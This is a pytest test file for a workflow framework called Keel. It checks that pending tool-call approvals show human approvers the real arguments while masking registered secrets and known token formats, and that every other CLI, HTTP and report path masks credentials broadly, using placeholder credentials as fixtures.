"""The approval view: an approver sees exactly what will run, less registered secrets and whole
known-format tokens, and every other way out masks broadly.

``mask_for_approval`` reads no text: it masks each exact value Keel knows (a tenant's
credentials, provider keys, ``KEEL_SECRET_ENV`` values, in every encoding ``scrub`` knows) and
each whole token of a known format (the ``KnownFormat`` table, PEM blocks, JWTs), and changes
nothing else. Every other way out (``mask_secrets``) masks all of that and more, and leaves an
approval view it is handed as it is.
"""

from __future__ import annotations

import ast
import base64
import contextlib
import datetime as dt
import enum
import html
import json
import re
import sqlite3
import sys
import uuid
from dataclasses import dataclass
from decimal import Decimal
from pathlib import Path, PurePosixPath
from types import SimpleNamespace
from typing import Any
from urllib.parse import quote, urlencode

import pytest
from hypothesis import HealthCheck, given, settings
from hypothesis import strategies as st
from tests.secret_cases import cli, page, serving
from tests.serve_support import _exchange, every_get
from tests.support import request_of

from keel import (
    FakeMessages,
    RunSuspended,
    Step,
    Tool,
    approve,
    durable_tool,
    pending_approvals,
    run,
    run_report,
    wrap_messages,
)
from keel import cli as keel_cli
from keel.ops import cli as runs_cli
from keel.ops.approval_view import APPROVAL_VIEW
from keel.ops.report import render_report
from keel.runtime.secret_names import ApprovalView, mask_for_approval, mask_secrets
from keel.serve import handler as served
from keel.store.readonly import open_readonly

PASSWORD = "Welcome1"  # no known format: the approver sees it
STRIPE = "sk_live_" + "Hb4Zq8xLmN3pQ7rT2vW"  # a known format: masked everywhere
REGISTERED = "harbor-maple-orchid-42"  # registered with KEEL_SECRET_ENV: masked everywhere
MASK = "***"


@pytest.fixture(autouse=True)
def _env(monkeypatch: pytest.MonkeyPatch) -> None:
    for name in ("KEEL_SECRET_NAMES", "KEEL_SECRET_ENV", "KEEL_STORE"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("KEEL_OPERATORS", "")


def _register(monkeypatch: pytest.MonkeyPatch, name: str, value: str) -> None:
    monkeypatch.setenv(name, value)
    monkeypatch.setenv("KEEL_SECRET_ENV", name)


# --- Which function masks with which masker ----------------------------------------------------
# Approval-view-ness is decided in one place: ``approval_view`` is the only caller of
# ``mask_for_approval``, and ``approval_call``, which also counts what the view hid, the only
# caller of ``mask_call_for_approval``. The tables are every function in ``src/keel`` that
# refers to a masker, and every function that reaches one of the two through others (calls
# followed through imports, ``self`` and module attributes). A new one fails here until it is
# put in a table.

SRC = Path(__file__).resolve().parents[2] / "src" / "keel"
MASKERS = {
    "mask_secrets",
    "mask_for_approval",
    "mask_call_for_approval",
    "approval_view",
    "approval_call",
}

# The two functions that make a value the approver's view, and the masker each calls: one
# value, and a request's whole call with the count of what was hidden.
VIEW = {
    "ops/approval_view.py:approval_view": "mask_for_approval",
    "ops/approval_view.py:approval_call": "mask_call_for_approval",
}

# The functions that ask for it, and which of the two they call: each reads a request that
# waits for a decision now.
SOURCES = {
    "ops/approval.py:pending_approvals": "approval_call",
    "ops/readmodel.py:waiting_on": "approval_call",
    "ops/readmodel.py:approval_calls": "approval_call",
    "telemetry/_otel.py:_RunScope._asked": "approval_view",
}

# Everything else: broad masking.
BROAD = {
    "ops/approval.py:waiting_requests_masked",
    "ops/cli.py:_list",
    "ops/cli.py:_start",
    "ops/cli.py:_tick",
    "ops/cli.py:_health",
    "ops/learning.py:_shown_label",
    "ops/overview.py:_brief_lines",
    "ops/overview.py:_line",
    "ops/readmodel.py:waiting_on_listed",
    "ops/readmodel.py:redact_shown",
    "ops/readmodel.py:_add_spans",
    "ops/readmodel.py:_check_view",
    "ops/readmodel.py:_scrub",
    "ops/readmodel.py:load_graph",
    "ops/report.py:run_report",
    "ops/report.py:run_view",
    "serve/ui/parts.py:_redact",
    "runtime/credentials.py:scrub_patterns",
    "runtime/tasks.py:result_body",
    "store/traces.py:main",
    "telemetry/_content.py:_plain",
    "telemetry/_content.py:text",
    "telemetry/_content.py:value",
    "telemetry/_otel.py:_name",
}

# Every function that reaches ``approval_view``, and the way out it serves (``APPROVAL_VIEW``),
# or ``dispatch`` for one that only routes to it.
REACH = {
    "ops/approval.py:pending_approvals": "pending_approvals()",
    "ops/readmodel.py:waiting_on": "GET /runs/<id>",
    "ops/readmodel.py:approval_calls": "GET /ui/runs/<id>",
    "telemetry/_otel.py:_RunScope._asked": "the approval-request telemetry event",
    "telemetry/_otel.py:_RunScope.finish": "the approval-request telemetry event",
    "ops/cli.py:_approver_lines": "keel runs show RUN",
    "ops/cli.py:_show": "keel runs show RUN",
    # One body for both: run_view masks broadly and keeps the approver's view of the request.
    "ops/report.py:run_view": "keel runs show RUN --json",
    "ops/cli.py:_parser": "dispatch",
    "ops/cli.py:main": "dispatch",
    "serve/handler.py:Handler._status": "GET /runs/<id>",
    "serve/handler.py:Handler._page": "GET /ui/runs/<id>",
    "serve/handler.py:_run_reads": "GET /ui/runs/<id>",
}


def _module(path: Path) -> str:
    parts = list(path.relative_to(SRC.parent).with_suffix("").parts)
    if parts[-1] == "__init__":
        parts.pop()
    return ".".join(parts)


def _graph() -> tuple[dict[str, set[str]], dict[str, str]]:
    """Each function of ``src/keel`` (``module:Class.name``) and the functions it refers to:
    a name defined in its module or imported from another, ``self.name`` in its class, and
    ``module.name`` for a module it imported. And each module's file."""

    files = {_module(path): path for path in sorted(SRC.rglob("*.py"))}
    edges: dict[str, set[str]] = {}
    for mod, path in files.items():
        tree = ast.parse(path.read_text(encoding="utf-8"))
        names: dict[str, str] = {}
        modules: dict[str, str] = {}
        for node in ast.walk(tree):
            if isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
                for alias in node.names:
                    target = f"{node.module}.{alias.name}"
                    if target in files:
                        modules[alias.asname or alias.name] = target
                    else:
                        names[alias.asname or alias.name] = f"{node.module}:{alias.name}"
            elif isinstance(node, ast.Import):
                for alias in node.names:
                    if alias.name in files:
                        modules[alias.asname or alias.name] = alias.name
        for node in tree.body:
            if isinstance(node, ast.FunctionDef | ast.AsyncFunctionDef | ast.ClassDef):
                names[node.name] = f"{mod}:{node.name}"

        def visit(
            node: ast.AST,
            prefix: str,
            cls: str | None,
            mod: str = mod,
            names: dict[str, str] = names,
            modules: dict[str, str] = modules,
        ) -> None:
            for child in ast.iter_child_nodes(node):
                if isinstance(child, ast.ClassDef):
                    visit(child, f"{prefix}{child.name}.", child.name)
                elif isinstance(child, ast.FunctionDef | ast.AsyncFunctionDef):
                    refers: set[str] = set()
                    for item in ast.walk(child):
                        if isinstance(item, ast.Name) and item.id in names:
                            refers.add(names[item.id])
                        elif isinstance(item, ast.Attribute) and isinstance(item.value, ast.Name):
                            if item.value.id in ("self", "cls") and cls:
                                refers.add(f"{mod}:{cls}.{item.attr}")
                            elif item.value.id in modules:
                                refers.add(f"{modules[item.value.id]}:{item.attr}")
                    edges[f"{mod}:{prefix}{child.name}"] = refers
                    visit(child, f"{prefix}{child.name}.", cls)

        visit(tree, "", None)
    where = {mod: path.relative_to(SRC).as_posix() for mod, path in files.items()}
    return edges, where


EDGES, FILES = _graph()


def _short(qualified: str) -> str:
    mod, name = qualified.split(":")
    return f"{FILES[mod]}:{name}"


def test_every_way_out_refers_to_exactly_one_masker_and_the_approval_view_is_decided_once() -> None:
    found: dict[str, set[str]] = {}
    for qualified, refers in EDGES.items():
        if FILES[qualified.split(":")[0]] == "runtime/secret_names.py":
            continue  # where the maskers are defined
        maskers = {item.rsplit(":", 1)[1] for item in refers} & MASKERS
        if maskers:
            found[_short(qualified)] = maskers
    assert set(found) == set(VIEW) | set(SOURCES) | BROAD, (
        "a function refers to a masker and is not in a table: "
        f"{sorted(set(found) ^ (set(VIEW) | set(SOURCES) | BROAD))}"
    )
    for where, maskers in found.items():
        wanted = VIEW.get(where) or SOURCES.get(where) or "mask_secrets"
        assert maskers == {wanted}, f"{where} refers to {sorted(maskers)}, not {wanted}"


def test_only_the_documented_ways_out_reach_the_approval_view() -> None:
    reach: set[str] = set()
    todo = {"keel.ops.approval_view:approval_view", "keel.ops.approval_view:approval_call"}
    while todo:
        found = {name for name, refers in EDGES.items() if refers & todo and name not in reach}
        reach |= found
        todo = found
    shown = {_short(name) for name in reach}
    assert shown == set(REACH), (
        f"a function reaches the approval view and is not listed: {sorted(shown ^ set(REACH))}"
    )
    assert set(REACH.values()) - {"dispatch"} == set(APPROVAL_VIEW)
    for where in ("ops/cli.py:_start", "ops/cli.py:_tick", "ops/cli.py:_list"):
        assert where not in shown, where


# --- What each way out shows of a waiting request ----------------------------------------------


def _seed(store: str) -> None:
    def fetch() -> dict[str, str]:
        return {"db_password": "Spring25", "region": "eu-west-1"}

    def login(host: str, password: str, api_key: str, token: str, prior: object) -> dict:
        return {"ok": True}

    args = {"host": "db.internal", "password": PASSWORD, "api_key": STRIPE, "token": REGISTERED}
    result = run(
        name="login",
        goal="g",
        steps=(
            Step("fetch", tool="fetch", system="db", access="read"),
            Step("login", tool="login", args=args, system="db", access="write"),
        ),
        tools=(Tool("fetch", fetch), Tool("login", login, approval="rv")),
        store=store,
        run_id="p1",
        tool_allow={"db:read", "db:write"},
    )
    assert result.status == "waiting"


def test_the_approver_sees_what_will_run_and_every_other_way_out_masks_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _register(monkeypatch, "DEPLOY_TOKEN", REGISTERED)
    store = str(tmp_path / "s.sqlite")
    _seed(store)
    (asked,) = pending_approvals(store, "p1")
    assert asked["arguments"] == {
        "host": "db.internal",
        "password": PASSWORD,
        "api_key": "***",
        "token": "[redacted]",
    }
    # The earlier output the call reads, as the approver sees it.
    assert asked["reads"] is not None and "Spring25" in json.dumps(asked["reads"])
    approval = {
        "pending_approvals": json.dumps(asked),
        "keel runs show": cli("show", "p1", "--store", store),
        "keel runs show --json": cli("show", "p1", "--store", store, "--json"),
    }
    broad = {
        "run_report()": json.dumps(run_report(store, "p1"), default=str),
        "render_report()": render_report(run_report(store, "p1")),
        "keel runs list --json": cli("list", "--store", store, "--json"),
        "keel runs report": cli("report", "p1", "--store", store),
    }
    with serving(store) as base:
        for path in ("/runs/p1", "/ui/runs/p1"):
            approval[path] = page(base + path)
        broad["/runs/p1/report"] = page(base + "/runs/p1/report")
        whole = approval["/ui/runs/p1"]
    for where, text in approval.items():
        assert PASSWORD in text, f"{where} hid what will run"
        assert "Spring25" in text or where == "/runs/p1", f"{where} hid the reads"
    for where, text in {**approval, **broad}.items():
        assert STRIPE not in text, f"{where} showed a known credential format"
        assert REGISTERED not in text, f"{where} showed a registered secret"
    for where, text in broad.items():
        assert PASSWORD not in text and "Spring25" not in text, f"{where} showed a password"
    # ``keel runs list`` shows the waiting request too, masked broadly.
    assert '"waiting_on"' in broad["keel runs list --json"]
    assert "db.internal" in broad["keel runs list --json"]
    # One page holds both: the approval panel shows what will run, its report tab masks it.
    panel = whole[whole.index("Call: <code>login</code>") :][:400]
    assert PASSWORD in panel and "db.internal" in panel
    report = whole[whole.index("id='tab-report'") :]
    assert "db.internal" in report and PASSWORD not in report


def test_a_marked_approval_view_passes_through_broad_masking() -> None:
    seen = mask_for_approval({"password": PASSWORD, "key": STRIPE}, secrets=())
    assert isinstance(seen, ApprovalView)
    assert seen == {"password": PASSWORD, "key": "***"}
    # A payload that holds the approver's view keeps it; the rest is masked broadly.
    page_value = mask_secrets({"call": seen, "input": {"password": PASSWORD}})
    assert page_value == {
        "call": {"password": PASSWORD, "key": "***"},
        "input": {"password": "***"},
    }
    # A part taken out of the view is still the view.
    assert isinstance(seen["password"], ApprovalView)


GATE = "Welcome1x"  # no known format, and in no other text below

GATE_TASKS = f"""
from keel import Step, Tool, run


def login(password):
    return {{"ok": True}}


def gate(call):
    return run(
        name="gate",
        goal="g",
        steps=(
            Step("login", tool="login", args={{"password": {GATE!r}}}, system="db", access="write"),
        ),
        tools=(Tool("login", login, approval="rv"),),
        store=call.store,
        run_id=call.run_id,
        input=call.input,
        tool_allow={{"db:write"}},
    )


TASKS = {{"gate": gate}}
"""

# ``keel`` commands that print no run data.
QUIET_KEEL = {"serve", "migrate", "grants", "temporal"}
POST_BODY = {"by": "ops", "request": "000000000000", "verdict": "hit", "step": "login.0"}


def _commands(store: str, app: str) -> tuple[dict, dict, dict]:
    """Every ``keel runs`` command: the starts, the reads on the runs that wait, and the ones
    that decide or change ``w2``."""

    on = ["--store", store]
    starts = {
        "start w1": ["start", "gate", "w1", "--app", app, *on],
        "start w2 --json": ["start", "gate", "w2", "--app", app, *on, "--json"],
        "start w3": ["start", "gate", "w3", "--app", app, *on],
    }
    reads = {
        "list": ["list", *on],
        "list --json": ["list", *on, "--json"],
        "due": ["due", *on],
        "health": ["health", *on],
        "health --json": ["health", *on, "--json"],
        "tick": ["tick", "--app", app, *on],
        "tick --json": ["tick", "--app", app, *on, "--json"],
        "prune": ["prune", "--older-than", "1s", "--dry-run", *on],
    }
    for run_id in ("w1", "w2"):
        for verb in ("show", "report"):
            reads[f"{verb} {run_id}"] = [verb, run_id, *on]
            reads[f"{verb} {run_id} --json"] = [verb, run_id, *on, "--json"]
    changes = {
        "signal": ["signal", "w2", "go", "--payload", "{}", *on],
        "label": ["label", "w2", "miss", "--by", "ops", *on],
        "retry": ["retry", "w2", "login", "--by", "ops", *on],
        "pause": ["pause", "w2", "--by", "ops", *on],
        "resume": ["resume", "w2", "--by", "ops", *on],
        "release-hold": ["release-hold", "1", "--by", "ops", *on],
        "void-charge": ["void-charge", "1", "--by", "ops", "--note", "n", *on],
        "deny": ["deny", "w2", "login.0", "--by", "ops", *on],
        "cancel": ["cancel", "w2", "--by", "ops", *on],
    }
    return starts, reads, changes


def test_every_command_and_route_is_run_against_a_waiting_request() -> None:
    commands = {argv[0] for table in _commands("s", "a:B") for argv in table.values()}
    assert commands | {"approve"} == set(runs_cli.COMMANDS)
    assert set(keel_cli.COMMANDS) == {"runs", "traces"} | QUIET_KEEL


def test_the_password_of_a_waiting_request_shows_only_on_the_approval_view(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Every ``keel runs`` and ``keel`` command and every HTTP route is run against runs that
    wait on ``{"password": GATE}``: the password appears verbatim on the documented
    approval-view list (``keel.ops.approval_view``) only, and never for a decided request."""

    _register(monkeypatch, "DEPLOY_TOKEN", REGISTERED)
    (tmp_path / "gate_tasks.py").write_text(GATE_TASKS, encoding="utf-8")
    monkeypatch.syspath_prepend(str(tmp_path))
    monkeypatch.delitem(sys.modules, "gate_tasks", raising=False)
    import gate_tasks  # type: ignore[import-not-found]

    app, store = "gate_tasks:TASKS", str(tmp_path / "s.sqlite")
    starts, reads, changes = _commands(store, app)
    shown = {f"keel runs {where}": cli(*argv) for where, argv in starts.items()}
    started = shown["keel runs start w1"]
    assert "w1" in started and "decide with" in started and "keel runs show w1" in started
    assert '"password": "***"' in started
    shown["pending_approvals(w1)"] = json.dumps(pending_approvals(store, "w1"))
    shown |= {f"keel runs {where}": cli(*argv) for where, argv in reads.items()}
    for run_id in ("w1", "w2", "w3"):
        shown[f"keel traces {run_id}"] = cli("traces", run_id, "--store", store, main=keel_cli.main)
    with serving(store, gate_tasks.TASKS) as base:
        for path in every_get(("w1", "w2")):
            shown[f"GET {path}"] = page(base + path, status=None)
        # A decision stored and not read yet: no one decides the request now.
        (asked,) = pending_approvals(store, "w3")
        decide = ["w3", asked["step"], "--by", "ops", "--request", asked["request"]]
        shown["keel runs approve w3"] = cli("approve", *decide, "--store", store)
        shown["keel runs show w3 (decided)"] = cli("show", "w3", "--store", store)
        shown["keel runs show w3 --json (decided)"] = cli("show", "w3", "--store", store, "--json")
        shown["GET /runs/w3 (decided)"] = page(base + "/runs/w3", status=None)
        shown["GET /ui/runs/w3 (decided)"] = page(base + "/ui/runs/w3", status=None)
        shown["keel runs tick (w3 goes on)"] = cli("tick", "--app", app, "--store", store)
        shown["GET /ui/runs/w3 (done)"] = page(base + "/ui/runs/w3", status=None)
        shown |= {f"keel runs {where}": cli(*argv) for where, argv in changes.items()}
        body = json.dumps({"task": "gate", "run_id": "h1"}).encode()
        shown["POST /runs gate"] = page(base + "/runs", body, status=None)
        for verb in served._VERBS:
            body = json.dumps(POST_BODY).encode()
            shown[f"POST /runs/w2/{verb}"] = page(f"{base}/runs/w2/{verb}", body, status=None)
    approver = {"pending_approvals(w1)"}
    for run_id in ("w1", "w2"):
        approver |= {f"keel runs show {run_id}", f"keel runs show {run_id} --json"}
        approver |= {f"GET /runs/{run_id}", f"GET /ui/runs/{run_id}"}
    assert {where for where, text in shown.items() if GATE in text} == approver
    assert run_report(store, "w3")["status"] == "done"
    # The ways out did show the request, masked.
    assert "login" in shown["keel runs start w2 --json"]
    assert "w3" in shown["GET /ui/runs/w3 (decided)"]


def test_the_approve_button_sends_the_stored_step_name_and_it_decides(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A registered word in a step name is masked on the page, and the button sends the
    stored name, so the decision it posts is accepted."""

    _register(monkeypatch, "DB_PASSWORD", "postgres")
    store = str(tmp_path / "s.sqlite")

    def backup(db: str) -> dict[str, bool]:
        return {"ok": True}

    def start() -> Any:
        return run(
            name="b",
            goal="g",
            steps=(Step("backup_postgres", tool="backup", args={"db": "orders"}, system="db"),),
            tools=(Tool("backup", backup, approval="review"),),
            store=store,
            run_id="r1",
            tool_allow={"db"},
        )

    assert start().status == "waiting"
    with serving(store) as base:
        shown = page(base + "/ui/runs/r1")
        button = shown.split("data-verb='approve'", 1)[1].split(">", 1)[0]
        step = button.split("data-step='", 1)[1].split("'")[0]
        request = button.split("data-request='", 1)[1].split("'")[0]
        assert "postgres" in step and "redacted" not in step and "***" not in step, button
        # The page shows the step name masked elsewhere.
        assert "backup_[redacted]" in shown or "backup_***" in shown
        deny = shown.split("data-verb='deny'", 1)[1].split(">", 1)[0]
        assert f"data-step='{step}'" in deny and f"data-request='{request}'" in deny
        body = json.dumps({"by": "sam", "step": step, "request": request}).encode()
        same = {"Origin": base, "Sec-Fetch-Site": "same-origin"}
        status, raw, _ = _exchange(base + "/runs/r1/approve", body, timeout=30, headers=same)
        assert status == 200, raw
        assert json.loads(raw)["decision"] == "approve"
    assert start().status == "done"


# --- What the store keeps of a call that asks, and what the approver sees ----------------------
# The stored row keeps the arguments the call runs with, less exact known secrets. A default the
# caller did not pass is stored only when it is a number, a bool, None or empty; any other
# default is stored as ``[default]``, with no digest a short secret could be guessed back from.

SECRET = "sk_live_hunter2hunter2hunter2"


class Color(enum.Enum):
    KEY = SECRET


@dataclass
class Creds:
    user: str
    token: str


class Model:
    """Shaped like a pydantic v2 model: the hash reads ``model_fields`` and ``model_dump``."""

    model_fields = {"user": None, "password": None}

    def __init__(self, *, user: str, password: str) -> None:
        self.user = user
        self.password = password

    def model_dump(self, mode: str = "python") -> dict[str, str]:
        return {"user": self.user, "password": self.password}


# Every type the approval's hash takes, each holding the secret.
_VALUES: dict[str, Any] = {
    "str": SECRET,
    "bytes": SECRET.encode(),
    "bytearray": bytearray(SECRET.encode()),
    "memoryview": memoryview(SECRET.encode()),
    "list": [SECRET],
    "tuple": (SECRET,),
    "dict": {"value": SECRET},
    "int_keyed_map": {1: SECRET},
    "set": {SECRET},
    "frozenset": frozenset({SECRET}),
    "dataclass": Creds("bob", SECRET),
    "pydantic": Model(user="bob", password=SECRET),
    "enum": Color.KEY,
    "namespace": SimpleNamespace(value=SECRET),
    "decimal": Decimal("4242424242424242"),
    "uuid": uuid.UUID("12345678-1234-5678-1234-567812345678"),
    "path": PurePosixPath("/keys") / SECRET,
    "datetime": dt.datetime(2031, 5, 6, 7, 8, 9),
    "date": dt.date(2031, 5, 6),
    "time": dt.time(7, 8, 9),
    "timedelta": dt.timedelta(seconds=4242424242),
    "int": 4242424242424242,
    "float": 4242424242.25,
}

# The values that hold no credential: the approver sees them as they will run.
_PLAIN = {"date", "datetime", "decimal", "float", "int", "time", "timedelta", "uuid"}

# The key glued to other text (``/keys/sk-...``): the approval view masks a whole token only.
_GLUED = {"path"}


def _giveaways(value: Any) -> list[str]:
    """The texts of ``value`` whose presence in a row would show it."""

    found = [SECRET, base64.b64encode(SECRET.encode()).decode()]
    if isinstance(value, Decimal | uuid.UUID | int | float | dt.timedelta):
        found.append(str(value) if not isinstance(value, dt.timedelta) else "4242424242")
    if isinstance(value, dt.datetime | dt.date | dt.time):
        found.append(value.isoformat())
    return found


def _stored(store: str, run_id: str) -> str:
    """The raw approval rows and events: what the store keeps."""

    with open_readonly(store) as reader:
        rows = reader.fetchall(
            "SELECT result FROM idempotency WHERE key LIKE ?", (f"{run_id}:wait:%",)
        )
        events = reader.fetchall("SELECT value FROM events")
    return "\n".join([str(r["result"]) for r in rows] + [str(e["value"]) for e in events])


def _suspend(store: str, fn: Any, *args: Any, **kwargs: Any) -> dict[str, Any]:
    """Call ``fn`` as a durable tool that asks for approval, and the request it waits on."""

    tool = durable_tool(fn, name="send", approval="review")
    with pytest.raises(RunSuspended):
        with wrap_messages(FakeMessages([]), store=store, run_id="r", spend_cap=1.0):
            tool(*args, **kwargs)
    (asked,) = pending_approvals(store, "r")
    return dict(asked)


@pytest.mark.parametrize("kind", sorted(_VALUES))
def test_a_known_credential_of_any_type_is_masked_for_the_approver(
    tmp_path: Path, kind: str
) -> None:
    value = _VALUES[kind]
    store = str(tmp_path / "s.sqlite")
    asked = _suspend(store, lambda to, api_key: "ok", "bob", api_key=value)
    shown = json.dumps(asked, default=str)
    if kind in _PLAIN:
        # Not a credential by its format: the approver sees it, whatever its name.
        assert asked["arguments"]["api_key"] != MASK
        assert any(text in shown for text in _giveaways(value)[2:]), kind
    elif kind in _GLUED:
        assert str(value) in shown, kind
    else:
        for text in _giveaways(value):
            assert text not in shown, (kind, text)
    # The report masks it by name.
    reported = json.dumps(run_report(store, "r"), default=str)
    for text in _giveaways(value):
        assert text not in reported, (kind, text)
    # Inside another value, under a name the approval view does not read.
    inside = str(tmp_path / "inside.sqlite")
    request = {"url": "https://x.test", "token": value, 7: "seven"}
    asked = _suspend(inside, lambda to, request: "ok", "bob", request=request)
    shown = json.dumps(asked, default=str)
    assert "https://x.test" in shown and "seven" in shown
    if kind in _GLUED:
        assert str(value) in shown
    else:
        for text in _giveaways(value)[:2]:
            assert text not in shown, (kind, text)


def test_the_store_keeps_the_arguments_the_call_runs_with(tmp_path: Path) -> None:
    store = str(tmp_path / "s.sqlite")
    sent = {"to": "bob", "password_confirmation": "hunter2hunter2"}
    asked = _suspend(store, lambda to, password_confirmation: "ok", **sent)
    assert json.loads(_stored(store, "r").splitlines()[0])["call"]["arguments"] == sent
    # The approver sees what will run: it is not a registered secret nor a known format.
    assert asked["arguments"] == sent
    # The report masks it by name.
    assert "hunter2hunter2" not in json.dumps(run_report(store, "r"), default=str)
    # The request id is the stored one: masking for display never changes what is decided.
    assert asked["request"] == request_of(store, "r", asked["step"])


def test_a_known_credential_inside_objects_is_masked(tmp_path: Path) -> None:
    store = str(tmp_path / "s.sqlite")
    asked = _suspend(
        store,
        lambda to, account, login, creds: "ok",
        "bob",
        account=Creds("bob", SECRET),
        login=Model(user="bob", password=SECRET),
        creds=Creds("bob", SECRET),
    )
    assert asked["arguments"]["account"]["fields"] == {"user": "bob", "token": MASK}
    # Nothing is hidden by its name alone: the approver sees the object and its user.
    assert asked["arguments"]["creds"]["fields"] == {"user": "bob", "token": MASK}
    assert asked["arguments"]["login"]["fields"] == {"user": "bob", "password": MASK}
    assert SECRET not in json.dumps(asked, default=str)
    assert SECRET not in json.dumps(run_report(store, "r"), default=str)


def test_bytes_are_stored_as_text_or_by_size_never_as_base64(tmp_path: Path) -> None:
    key = "sk-ant-api03-" + "Q" * 80
    store = str(tmp_path / "s.sqlite")
    asked = _suspend(
        store, lambda to, **kw: "ok", "bob", body=f"use {key}".encode(), blob=b"\xff\xfe\x00\x01"
    )
    stored = json.loads(_stored(store, "r").splitlines()[0])["call"]
    assert stored["arguments"]["kw"] == {"body": f"use {key}", "blob": "[4 bytes]"}
    assert "base64" not in json.dumps(stored)
    assert asked["arguments"]["kw"]["body"] == "use ***"


def test_defaults_that_could_hold_a_secret_are_stored_with_no_digest(tmp_path: Path) -> None:
    store = str(tmp_path / "s.sqlite")
    sent: list[tuple] = []

    def send(
        to: str,
        auth: tuple = ("bob", "hunter2hunter2"),
        conn: str = "pw=hunter3hunter3",
        amount: int = 10,
        urgent: bool = False,
        cc: str = "",
        api_key: bytes = b"sk-live-default-key-0000",
    ) -> str:
        sent.append((to, auth, conn, amount))
        return "ok"

    shown = _suspend(store, send, "alice")["arguments"]
    # Not even the store has a default the caller did not pass.
    blob = _stored(store, "r")
    for text in ("hunter2hunter2", "hunter3hunter3", "sk-live-default", "c2stbGl2ZS1kZWZhdWx0"):
        assert text not in blob
    stored = json.loads(blob.splitlines()[0])["call"]["arguments"]
    assert stored["to"] == "alice"
    assert stored["amount"] == 10 and stored["urgent"] is False and stored["cc"] == ""
    assert stored["auth"] == stored["conn"] == stored["api_key"] == "[default]"
    assert shown["amount"] == 10 and shown["conn"] == "[default]"
    approve(store, "r", "review", by="sam", request=request_of(store, "r", "review"))
    with wrap_messages(FakeMessages([]), store=store, run_id="r", spend_cap=1.0):
        durable_tool(send, name="send", approval="review")("alice")
    assert sent == [("alice", ("bob", "hunter2hunter2"), "pw=hunter3hunter3", 10)]


def test_a_step_list_approval_masks_a_known_credential_on_display(tmp_path: Path) -> None:
    store = str(tmp_path / "s.sqlite")
    result = run(
        name="mail",
        goal="Send",
        steps=[Step("send", tool="send", args={"to": "x@y.test", "token": SECRET}, system="mail")],
        tools=[Tool("send", lambda to, token, conn="pw=hunter3hunter3": {}, approval="review")],
        model=lambda step: "text",
        store=store,
        run_id="m",
        tool_allow={"mail"},
    )
    assert result.status == "waiting"  # type: ignore[attr-defined]
    assert "hunter3hunter3" not in _stored(store, "m")
    (asked,) = pending_approvals(store, "m")
    assert SECRET not in json.dumps(asked, default=str)
    assert asked["arguments"]["token"] == MASK and asked["arguments"]["conn"] == "[default]"


# --- Text the approval view shows as it is ------------------------------------------------------

TEXT = {
    "a Slack form body": urlencode(
        {"channel": "C1", "text": "Deploy https://ci.example.com done. Note: ping ops@example.com"}
    ),
    "a Twilio form body": urlencode(
        {"Body": "Grafana at http://grafana.internal:3000 - owner alice@example.com"}
    ),
    "a query value": urlencode({"q": "see https://status.example.com at 10:30 cc bob@example.com"}),
    "JSON text after \\n": json.dumps({"body": "http://api.example.com:8443\nops@example.com"}),
    "JSON text after \\t": json.dumps({"rows": "http://svc.example.com:8080\tops@example.com"}),
    "a URL password": "postgres://app:Welcome1@db.internal:5432/prod",
    "a percent-encoded DSN": urlencode({"dsn": "postgres://app:Welcome1@db/prod"}),
    "an Authorization header": "Authorization: Basic dXNlcjpXZWxjb21lMQ==",
    "a DOMAIN user": "http://CORP\\alice:Winter2024!@proxy.corp:3128",
    # Ordinary values that only look like a key.
    "cache key of an md5": "key-" + "5d41402abc4b2a76b9719d911017c592",
    "fc- id of an md5": "fc-5d41402abc4b2a76b9719d911017c592",
    "dotted host": "api.dp.ct.eu-west-1-prod-cluster-01.internal.example.com",
    "sk- word + uuid": "sk-tee-1f2e3d4c-5b6a-4789-8abc-def012345678",
    "a certificate in base64": "LS0tLS1CRUdJTiBDRVJUSUZJQ0FURS0tLS0tCk1JSUM",
    "a uuid": "1f2e3d4c-5b6a-4789-8abc-def012345678",
    "a git sha": "0123456789abcdef0123456789abcdef01234567",
    "a phc_ project key": "phc_Ab3dEf7hIj9kLm1nOp2qRs4tUv6wXy8zAb3dEf7hIj9k",
    "a mapbox public token": "pk.eyJ1IjoiYWNtZSIsImEiOiJjbDEyMzQ1Njc4OTBhYmNkZWYifQ.Ab3dEf7h",
    "a gitlab-like word": "glrt-runner-config-production",
    "base64 json": "eyJpZCI6MTIzLCJuYW1lIjoiYWNtZSJ9",
}


@pytest.mark.parametrize("case", TEXT)
def test_the_approval_view_shows_text_as_it_is(case: str) -> None:
    text = TEXT[case]
    assert mask_for_approval({"v": text}, secrets=())["v"] == text
    assert mask_for_approval(text, secrets=()) == text


def test_a_known_token_in_that_text_is_replaced_where_it_stands() -> None:
    key = "ghp_" + "A1b2C3d4" * 5
    text = f"channel=C1&token={key}&text=Deploy+https%3A%2F%2Fci.example.com"
    assert mask_for_approval(text, secrets=()) == text.replace(key, "***")
    # Glued to a path or a percent-escape, it is no whole token: shown.
    for glued in (f"/repos/{key}", f"text=hello%0A{key}"):
        assert mask_for_approval(glued, secrets=()) == glued
        assert key not in mask_secrets(glued)
    # A Square token with a dash or an underscore is one token.
    square = "EAAA" + "EOuLQPDbYfz4k-u1Mn_Ab3d" + "Ef7hIj9kLm1nOp2qRs4tUv6wXy8zAb3dEf7hIj"
    said = f"Authorization header value: {square}"
    assert square not in mask_for_approval(said, secrets=()) and square not in mask_secrets(said)


def test_a_known_key_format_used_as_a_dict_key_is_masked_in_the_report(tmp_path: Path) -> None:
    key = "sk-ant-api03-" + "Ab3dEf6hIj" * 9
    value = {key: 1, "in": {f"{key}": [key]}, "plain": 2}
    shown = mask_secrets(value)
    assert key not in json.dumps(shown) and shown["plain"] == 2 and len(shown) == 3
    store = str(tmp_path / "s.sqlite")
    assert durable_tool(lambda: value, store=store, run_id="r", name="t")() == value
    report = run_report(store, "r")
    assert key not in json.dumps(report, default=str) + render_report(report)


def test_a_registered_value_in_a_key_is_masked_by_both_views(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _register(monkeypatch, "DEPLOY_TOKEN", REGISTERED)
    value = {"by_env": {REGISTERED: {"scopes": ["deploy"]}, "other": 1}}
    for shown in (mask_for_approval(value), mask_secrets(value)):
        text = json.dumps(shown)
        assert REGISTERED not in text, text
        assert "scopes" in text and "other" in text
    # Two keys that mask alike are both kept.
    both = {REGISTERED: 1, f"x-{REGISTERED}": 2, "x-***": 3}
